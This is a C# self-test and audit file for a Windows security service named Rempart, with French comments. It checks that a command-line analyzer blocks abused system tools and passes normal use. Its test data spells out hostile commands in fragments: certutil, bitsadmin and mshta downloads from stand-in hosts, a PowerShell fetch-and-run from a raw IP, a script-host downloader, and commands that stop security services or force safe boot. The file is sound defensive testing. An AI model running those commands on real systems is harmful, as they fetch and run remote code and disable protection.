using System.Text;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Rules;
using Rempart.Core.Models;
using Rempart.Core.Util;

namespace Rempart.Service.Cli;

/// <summary>Auto-tests et audit du jugement des outils (ToolAbuse, ScriptTransfer) et de la forteresse.</summary>
internal static class ToolTests
{
    private const string Sys = @"C:\Windows\System32\";

    /// <summary>Assemble une chaîne à l'exécution (nos binaires ne contiennent aucun motif sensible contigu).</summary>
    private static string S(params string[] parts) => string.Concat(parts);

    public static void Run(ScanEngine engine, ScanOptions options, Action<string, bool, string> truth)
    {
        (int Score, bool Seen) Judge(string image, string command, string? parent)
        {
            var a = CommandLineAnalyzer.Analyze(engine.Rules, image, command, parent);
            return (a.Score, a.ToolFinding is not null);
        }

        void Blocked(string name, string image, string command, string? parent = null)
        {
            var (score, _) = Judge(image, command, parent);
            truth($"Outil détourné : {name} ({score})", score >= options.MaliciousThreshold, "lancement refusé");
        }

        void Watched(string name, string image, string command, string? parent = null)
        {
            var (score, seen) = Judge(image, command, parent);
            truth($"Transfert ordinaire : {name} ({score})", seen && score < options.SuspiciousThreshold, "noté, jamais bloqué");
        }

        void Legit(string image, string command, string? parent = null)
        {
            var (score, seen) = Judge(image, command, parent);
            string shown = command.Length > 60 ? command[..60] + "…" : command;
            truth($"Usage normal : {shown} ({score})", score < options.SuspiciousThreshold && !seen, "aucune remarque");
        }

        const string cmd = Sys + "cmd.exe";
        string web = S("htt", "ps://exemple.invalid/");
        string raw = S("htt", "p://203.0.113.9/");
        string share = S(@"\\127.0.0.1\", "c$");

        Blocked("certutil (téléchargement)", Sys + "certutil.exe", S("certutil.exe -url", "cache -f ", web, "a.txt a.txt"), cmd);
        Blocked("certutil (variante -verifyctl)", Sys + "certutil.exe", S("certutil -verify", "ctl -split -f ", web, "a.txt"), cmd);
        Blocked("bitsadmin", Sys + "bitsadmin.exe", S("bitsadmin /trans", "fer n /priority foreground ", web, "a.txt C:\\Temp\\a.txt"), cmd);
        Blocked("outil de Defender", @"C:\Program Files\Windows Defender\MpCmdRun.exe", S("MpCmdRun.exe -Download", "File -url ", web, "a.txt -path C:\\Temp\\a.txt"), cmd);
        Blocked("finger", S(Sys, "fin", "ger.exe"), S("fin", "ger base64@exemple.invalid"), cmd);
        Blocked("IMEWDBLD", Sys + @"IME\SHARED\IMEWDBLD.exe", S("IMEWDBLD.exe ", web, "a.dic"), cmd);
        Blocked("certreq (envoi)", Sys + "certreq.exe", S("CertReq -Po", "st -config ", web, " C:\\Windows\\win.ini C:\\Temp\\r.txt"), cmd);
        Blocked("certoc", Sys + "certoc.exe", S("certoc.exe -GetCA", "CAPS ", web, "a.ps1"), cmd);
        Blocked("sqlcmd", @"C:\Program Files\sqlcmd\sqlcmd.exe", S("sqlcmd.exe -i ", web, "a.sql -o C:\\Temp\\a.txt"), cmd);
        Blocked("curl -k vers un programme", Sys + "curl.exe", S("curl.exe -k ", web, "a.dll -o C:\\Users\\Public\\a.dll"), cmd);
        Blocked("mshta distant", Sys + "mshta.exe", S("mshta.exe ", web, "a.hta"), cmd);
        Blocked("regsvr32 distant", Sys + "regsvr32.exe", S("regsvr32 /s /n ", "/u /i:", web, "a.sct scr", "obj.dll"), cmd);
        Blocked("wmic lance un programme", Sys + @"wbem\WMIC.exe", S("wmic process ca", "ll create \"calc.exe\""), cmd);
        Blocked("script lancé depuis un partage", Sys + "wscript.exe", S("wscript.exe ", @"\\serveur\public\a.vbs"), cmd);
        Blocked("programme copié vers un partage administratif", cmd, S("cmd /c copy a.exe ", share, @"\Windows\Temp\a.exe"));
        Blocked("print détourné pour copier", Sys + "print.exe", S(@"print /D:C:\Temp\a.txt ", share, @"\a.txt"), cmd);
        Blocked("esentutl distant", Sys + "esentutl.exe", S("esentutl.exe /y ", share, @"\a.exe /d C:\Temp\a.exe /o"), cmd);
        Blocked("arrêt d'un service de sécurité (sc)", Sys + "sc.exe", "sc stop Rempart", cmd);
        Blocked("arrêt d'un service de sécurité (net)", Sys + "net.exe", "net stop WinDefend", cmd);
        Blocked("fin forcée de Rempart", Sys + "taskkill.exe", "taskkill /f /im Rempart.Service.exe", cmd);
        Blocked("déchargement du pilote", Sys + "fltMC.exe", "fltmc unload RempartDrv", cmd);
        Blocked("mode sans échec forcé", Sys + "bcdedit.exe", S("bcdedit /set {current} safe", "boot network"), cmd);

        Watched("curl vers un programme", Sys + "curl.exe", S("curl.exe -L -o setup.exe ", web, "setup.exe"), cmd);
        Watched("curl (envoi)", Sys + "curl.exe", S("curl.exe -F \"file=@C:\\Temp\\a.txt\" ", web), cmd);
        Watched("scp", Sys + @"OpenSSH\scp.exe", "scp C:\\Temp\\a.txt bob@serveur:/tmp/a.txt", cmd);
        Watched("sftp", Sys + @"OpenSSH\sftp.exe", "sftp bob@serveur", cmd);
        Watched("replace (copie locale)", Sys + "replace.exe", "replace C:\\Temp\\a.txt C:\\Users\\Bob /A", cmd);
        Watched("terminal qui appelle un outil détourné", cmd, S("cmd /c \"certutil -url", "cache -f ", web, "a.txt a.txt\""));

        Legit(Sys + "certutil.exe", "certutil -hashfile C:\\Users\\Bob\\setup.exe SHA256", cmd);
        Legit(Sys + "certutil.exe", "certutil -addstore Root autorite.cer", cmd);
        Legit(Sys + "certutil.exe", S("certutil -url", "cache * delete"), cmd);
        Legit(Sys + "bitsadmin.exe", "bitsadmin /list /allusers", cmd);
        Legit(Sys + "curl.exe", S("curl -s ", web, "api/v1/etat"), cmd);
        Legit(Sys + "curl.exe", S("curl -X POST -d nom=valeur ", web, "api"), cmd);
        Legit(Sys + "msiexec.exe", "msiexec /i C:\\Users\\Bob\\Downloads\\app.msi /qb", @"C:\Windows\explorer.exe");
        Legit(Sys + "msiexec.exe", "C:\\Windows\\System32\\msiexec.exe /V", Sys + "services.exe");
        Legit(Sys + "regsvr32.exe", "regsvr32 /s C:\\Program Files\\App\\ext.dll", @"C:\Windows\explorer.exe");
        Legit(Sys + "rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL desk.cpl", @"C:\Windows\explorer.exe");
        Legit(Sys + "mshta.exe", "mshta.exe C:\\Program Files\\App\\aide.hta", @"C:\Windows\explorer.exe");
        Legit(Sys + "wscript.exe", "wscript.exe C:\\Program Files\\App\\demarrage.vbs", @"C:\Windows\explorer.exe");
        Legit(Sys + "cscript.exe", "cscript //nologo C:\\Windows\\System32\\slmgr.vbs /dli", cmd);
        Legit(Sys + @"wbem\WMIC.exe", "wmic cpu get name", cmd);
        Legit(Sys + "hh.exe", "hh.exe C:\\Program Files\\App\\aide.chm", @"C:\Windows\explorer.exe");
        Legit(Sys + "expand.exe", "expand C:\\Temp\\a.cab -F:* C:\\Temp\\a", cmd);
        Legit(Sys + "findstr.exe", "findstr /s /i erreur *.log", cmd);
        Legit(Sys + "print.exe", @"print /D:\\imprimantes\bureau C:\Users\Bob\doc.txt", cmd);
        Legit(Sys + "xcopy.exe", "xcopy C:\\Projet D:\\Sauvegarde /E /I", cmd);
        Legit(Sys + "Robocopy.exe", @"robocopy C:\Projet \\NAS\Sauvegardes /MIR", cmd);
        Legit(Sys + "sc.exe", "sc query Rempart", cmd);
        Legit(Sys + "sc.exe", "sc stop Spooler", cmd);
        Legit(Sys + "net.exe", "net use Z: \\\\NAS\\photos", cmd);
        Legit(Sys + "taskkill.exe", "taskkill /f /im notepad.exe", cmd);
        Legit(Sys + "fltMC.exe", "fltmc filters", cmd);
        Legit(Sys + "bcdedit.exe", "bcdedit /enum", cmd);
        Legit(Sys + "reg.exe", "reg query HKCU\\Software", cmd);
        Legit(Sys + "ftp.exe", "ftp serveur.local", cmd);
        Legit(cmd, "cmd /c dir C:\\Users", @"C:\Windows\explorer.exe");
        Legit(cmd, "cmd /d /s /c \"npm run build\"", @"C:\Program Files\nodejs\node.exe");
        Legit(cmd, "cmd /c copy C:\\a.exe D:\\b.exe", @"C:\Windows\explorer.exe");
        Legit(@"C:\Program Files\Git\cmd\git.exe", S("git clone ", web, "projet.git C:\\Projet"), cmd);
        Legit(@"C:\Users\Bob\AppData\Local\Microsoft\WindowsApps\winget.exe", "winget install --id Mozilla.Firefox", cmd);
        Legit(Sys + @"WindowsPowerShell\v1.0\powershell.exe", "powershell -NoProfile -Command Get-ChildItem C:\\Temp", @"C:\Windows\explorer.exe");
        Legit(Sys + @"OpenSSH\ssh.exe", "ssh bob@serveur", cmd);
        Legit(@"C:\Program Files\Notepad++\updater\GUP.exe", S("gup.exe -v8.5 ", web), @"C:\Program Files\Notepad++\notepad++.exe");

        // Scripts qui s'exécutent : combinaisons sans usage honnête d'un côté, téléchargements banals de l'autre.
        void Script(string name, string text, bool fromFile, Func<ToolHit?, bool> expectation, string expected)
        {
            var hit = ScriptTransfer.Analyze(text, fromFile);
            truth($"Script : {name} ({hit?.Score ?? 0})", expectation(hit), expected);
        }

        string wsh = S("Set x = CreateObject(\"MSXML2.XML", "HTTP\") : Set s = CreateObject(\"ADODB.Str", "eam\") : s.Save", "ToFile \"a.txt\"");
        Script("téléchargeur Windows Script Host", wsh, false, h => h is { Score: >= 80 }, "bloqué");
        Script("programme d'une adresse IP brute puis exécution", S("(New-Object Net.Web", "Client).Download", "File('", raw, "a.exe','C:\\Temp\\a.exe'); Start-", "Process C:\\Temp\\a.exe"),
            false, h => h is { Score: >= 80 }, "bloqué");
        Script("téléchargement PowerShell banal", S("Invoke-Web", "Request ", web, "a.zip -OutFile C:\\Temp\\a.zip"), false, h => h is { Score: > 0 and < 50 }, "noté");
        Script("consultation d'une page Web", S("Invoke-Web", "Request ", web, " | Select StatusCode"), false, h => h is null, "aucune remarque");
        Script("module qui définit une fonction de téléchargement", S("function Get-Outil { [CmdletBinding()] param($u) Invoke-Web", "Request $u -OutFile $env:TEMP\\a.exe }"),
            true, h => h is null or { Score: < 50 }, "jamais bloqué");

        // Fichier de test EICAR : une menace quand c'est LE fichier, pas quand un programme en cite le texte.
        string eicar = S(@"X5O!P%@AP[4\PZX54(P^)7CC)7}$", "EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!$H+H*");
        byte[] pe = new byte[20_000];
        pe[0] = (byte)'M';
        pe[1] = (byte)'Z';
        Encoding.ASCII.GetBytes(eicar).CopyTo(pe, 12_000);
        var quoted = engine.ScanBuffer(pe, "bibliotheque.dll", options);
        truth($"Bibliothèque qui cite le texte EICAR ({quoted.Score})", quoted.Verdict == Verdict.Clean, "ignorée (faux positif corrigé)");

        // Premier thread d'un programme tout juste lancé : c'est Windows qui le démarre, pas une injection.
        truth("Discernement : démarrage normal d'un programme fils", Behavior.BehaviorJudge.IsLaunchThread(true, 100, 100, false), "pas une injection");
        truth("Discernement : thread créé par un autre programme", !Behavior.BehaviorJudge.IsLaunchThread(true, 100, 200, false), "injection étudiée");
        truth("Discernement : thread démarrant hors de tout fichier", !Behavior.BehaviorJudge.IsLaunchThread(true, 100, 100, true), "injection étudiée");

        // Forteresse
        truth("Forteresse : droits verrouillés du service", !SelfDefense.Citadel.BroadAdmin("D:(A;;CCLCSWRPWPDTLOCRSDRCWDWO;;;SY)(A;;CCLCSWRPLOCRRC;;;BA)(A;;CCLCSWLOCRRC;;;IU)"),
            "personne ne peut arrêter");
        truth("Forteresse : droits élargis repérés", SelfDefense.Citadel.BroadAdmin("D:(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)"), "verrou à reposer");
        truth("Forteresse : droits élargis repérés (masque)", SelfDefense.Citadel.BroadAdmin("D:(A;;0xf01ff;;;BA)"), "verrou à reposer");
        // Le service refuse l'ordre d'arrêt mais reste prévenu de l'extinction de Windows (construit ici sans être lancé).
        using (var host = Microsoft.Extensions.Hosting.Host.CreateApplicationBuilder().Build())
        using (var life = Microsoft.Extensions.DependencyInjection.ActivatorUtilities.CreateInstance<SelfDefense.FortressLifetime>(host.Services))
        {
            truth("Forteresse : ordre d'arrêt refusé, extinction acceptée", !life.CanStop && life.CanShutdown, "service verrouillé");
        }

        var strong = new AppSettings();
        var weak = strong.Clone();
        weak.Shields[ShieldIds.Process] = false;
        var louder = strong.Clone();
        louder.Notifications = !louder.Notifications;
        truth("Forteresse : désactiver un bouclier affaiblit la protection", SelfDefense.Citadel.Weakens(strong, weak), "code exigé");
        truth("Forteresse : changer les notifications n'affaiblit rien", !SelfDefense.Citadel.Weakens(strong, louder), "pas de code");
    }

    /// <summary>
    /// Audit « lignes de commande » : juge toutes les commandes réelles de ce PC (programmes en cours, démarrages, tâches,
    /// services) pour vérifier l'absence de faux positifs. Lecture seule.
    /// </summary>
    public static int CommandAudit(ScanEngine engine)
    {
        Console.OutputEncoding = Encoding.UTF8;
        var options = new ScanOptions();
        var commands = new List<(string Origin, string Image, string Command, string? Parent)>();
        var processes = Native.ProcessNative.Snapshot();
        var images = processes.ToDictionary(p => p.Pid, p => Native.ProcessNative.GetImagePath(p.Pid));
        foreach (var p in processes)
        {
            if (images[p.Pid] is { } image && Native.ProcessNative.GetCommandLine(p.Pid) is { Length: > 0 } line)
            {
                commands.Add(("en cours", image, line, images.GetValueOrDefault(p.ParentPid)));
            }
        }

        foreach (var change in Shields.PersistenceShield.CurrentEntries())
        {
            if (change.NewData is { Length: > 3 } data)
            {
                commands.Add(("démarrage", ImageOf(data), data, null));
            }
        }

        using (var services = Microsoft.Win32.Registry.LocalMachine.OpenSubKey(@"SYSTEM\CurrentControlSet\Services"))
        {
            foreach (string name in services?.GetSubKeyNames() ?? Array.Empty<string>())
            {
                using var key = services!.OpenSubKey(name);
                if (key?.GetValue("ImagePath") is string path && path.Length > 3)
                {
                    commands.Add(("service " + name, ImageOf(path), path, Sys + "services.exe"));
                }
            }
        }

        int noted = 0, suspicious = 0, blocked = 0;
        foreach (var (origin, image, command, parent) in commands.DistinctBy(c => (c.Image, c.Command)))
        {
            var a = CommandLineAnalyzer.Analyze(engine.Rules, image, command, parent);
            if (a.ToolFinding is null && a.Score < options.SuspiciousThreshold)
            {
                continue;
            }

            string level = a.Score >= options.MaliciousThreshold ? "BLOQUÉ" : a.Score >= options.SuspiciousThreshold ? "SUSPECT" : "noté";
            _ = level switch { "BLOQUÉ" => blocked++, "SUSPECT" => suspicious++, _ => noted++ };
            Console.WriteLine($"[{level,-7}] {a.Score,3}  ({origin}) {(command.Length > 160 ? command[..160] + "…" : command)}");
            foreach (var f in a.Findings)
            {
                Console.WriteLine($"               · {f}");
            }
        }

        Console.WriteLine();
        Console.WriteLine($"{commands.Count} commande(s) examinée(s) : {noted} notée(s), {suspicious} suspecte(s), {blocked} qui serai(en)t bloquée(s).");
        return blocked + suspicious > 0 ? 1 : 0;
    }

    private static string ImageOf(string command)
    {
        var parts = ToolAbuse.Split(Environment.ExpandEnvironmentVariables(command));
        return parts.Count > 0 ? parts[0] : command;
    }
}
